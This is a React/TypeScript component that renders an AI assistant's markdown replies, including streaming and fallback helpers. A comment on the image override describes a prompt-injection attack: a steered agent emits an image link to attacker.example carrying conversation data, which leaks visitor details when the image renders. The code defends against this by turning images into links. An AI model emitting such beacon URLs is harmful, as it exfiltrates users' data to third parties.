/* An assistant's answer, rendered from its markdown: in the hosted chat,
 * in an agent's Try it, which showed the answer's `**` and `- ` as text,
 * and in a notification's preview (an always-on agent's report). Raw HTML
 * is skipped, and images become links (see `img` below). A caller that
 * needs different elements -- a notification row is a button, so it
 * cannot hold a link -- passes `components` to override some of them.
 *
 * GitHub-flavoured markdown, so an agent's tables render as tables and not
 * as a paragraph of pipes, and a single line break stays a line break: an
 * agent writes "Total: 40\nDue: Friday" meaning two lines, and markdown's
 * own rule would join them. Both are loaded with the renderer, off the
 * first paint. */
import { lazy, Suspense, type ComponentProps } from 'react'
import type { Components } from 'react-markdown'

const loadRenderer = () => Promise.all([import('react-markdown'), import('remark-gfm'), import('remark-breaks')])

export const MarkdownRenderer = lazy(() =>
  loadRenderer().then(([md, gfm, breaks]) => ({
    default: (props: ComponentProps<typeof md.default>) => (
      <md.default remarkPlugins={[gfm.default, breaks.default]} {...props} />
    ),
  })),
)

/**
 * Start loading the renderer before an answer arrives (a message was just
 * sent), so the first words of the answer are not shown as raw markdown
 * while it loads. Safe to call any number of times.
 */
export function preloadMarkdown(): void {
  void loadRenderer().catch(() => undefined)
}

/**
 * Text as it reads without its markdown marks: what shows for the moment
 * the renderer is still loading, instead of "**Saturday**" with its stars.
 */
export function withoutMarks(text: string): string {
  return text
    .replace(/^```[^\n]*$/gm, '')
    .replace(/^#{1,6}\s+/gm, '')
    .replace(/\*\*([^*\n]+)\*\*/g, '$1')
    .replace(/__([^_\n]+)__/g, '$1')
    .replace(/`([^`\n]+)`/g, '$1')
    .replace(/\*\*|`/g, '')
}

/**
 * An answer still streaming in, with the marks it has opened and not yet
 * closed closed for now: "Here is **Satur" reads "Here is Satur" in bold,
 * not with its two stars, and an open code block or span stays code.
 * The next token arrives and the whole text is rendered again.
 */
export function closeOpenMarkdown(text: string): string {
  // A lone star at the very end is half of a "**" still on its way.
  let out = text.replace(/(^|[^*])\*$/, '$1')
  const fences = (out.match(/^```/gm) ?? []).length
  if (fences % 2 === 1) return `${out}\n\`\`\``
  // Outside code blocks, the marks of the last paragraph that are still open.
  const tail = out.slice(out.lastIndexOf('\n\n') + 1).replace(/```[\s\S]*?```/g, '')
  const ticks = (tail.match(/`/g) ?? []).length
  if (ticks % 2 === 1) return `${out}\``
  const bold = (tail.replace(/`[^`]*`/g, '').match(/\*\*/g) ?? []).length
  if (bold % 2 === 1) {
    out = out.replace(/\s+$/, '')
    // "**" with nothing after it yet: drop it rather than show it.
    return out.endsWith('**') ? out.slice(0, -2).replace(/\s+$/, '') : `${out}**`
  }
  return out
}

export function AssistantMarkdown({
  children,
  components,
  streaming = false,
}: {
  children: string
  components?: Components
  /** The answer is still arriving: marks it has opened are closed for now (closeOpenMarkdown). */
  streaming?: boolean
}) {
  const text = streaming ? closeOpenMarkdown(children) : children
  return (
    <Suspense fallback={<span className="whitespace-pre-wrap">{withoutMarks(text)}</span>}>
      <MarkdownRenderer
        skipHtml
        components={components ? { ...assistantMarkdownComponents, ...components } : assistantMarkdownComponents}
      >
        {text}
      </MarkdownRenderer>
    </Suspense>
  )
}

export const assistantMarkdownComponents: Components = {
  p: ({ children }) => <p className="mb-3 last:mb-0">{children}</p>,
  ul: ({ children }) => <ul className="mb-3 list-disc space-y-1 pl-5 last:mb-0">{children}</ul>,
  ol: ({ children }) => <ol className="mb-3 list-decimal space-y-1 pl-5 last:mb-0">{children}</ol>,
  li: ({ children }) => <li>{children}</li>,
  a: ({ children, href }) => (
    <a
      href={href}
      target="_blank"
      rel="noopener noreferrer"
      className="underline underline-offset-2"
    >
      {children}
    </a>
  ),
  // Assistant output is untrusted. Anyone who can steer the agent -- a
  // prompt injection planted in a web page it reads, a hostile tool
  // result, or a visitor who simply asks for it -- can make it emit
  // `![](https://attacker.example/x.png?d=...)`. Rendering that as a real
  // <img> makes the visitor's browser fetch the attacker's URL the instant
  // the bubble paints: a zero-click beacon that leaks the visitor's IP and
  // user agent, with conversation text encodable in the query string.
  // Show the reference as a link the visitor has to choose to follow.
  // (`src` has already been through react-markdown's default URL
  // transform, so the scheme is http/https.)
  img: ({ src, alt }) => (
    <a
      href={typeof src === 'string' ? src : undefined}
      target="_blank"
      rel="noopener noreferrer"
      className="underline underline-offset-2"
    >
      {alt || 'image'}
    </a>
  ),
  code: ({ children }) => (
    <code className="rounded bg-background/70 px-1 py-0.5 font-mono text-[0.9em]">{children}</code>
  ),
  pre: ({ children }) => (
    <pre className="mb-3 overflow-x-auto rounded-lg bg-background/70 p-3 last:mb-0">{children}</pre>
  ),
  blockquote: ({ children }) => (
    <blockquote className="mb-3 border-l-2 border-current/30 pl-3 last:mb-0">{children}</blockquote>
  ),
  // Agents answer with tables (a dependency report, an FX note); a wide one scrolls inside the bubble.
  table: ({ children }) => (
    <div className="mb-3 overflow-x-auto last:mb-0">
      <table className="w-full border-collapse text-left text-[0.92em]">{children}</table>
    </div>
  ),
  th: ({ children }) => <th className="border-b border-current/30 px-2 py-1 font-semibold">{children}</th>,
  td: ({ children }) => <td className="border-b border-current/10 px-2 py-1 align-top">{children}</td>,
}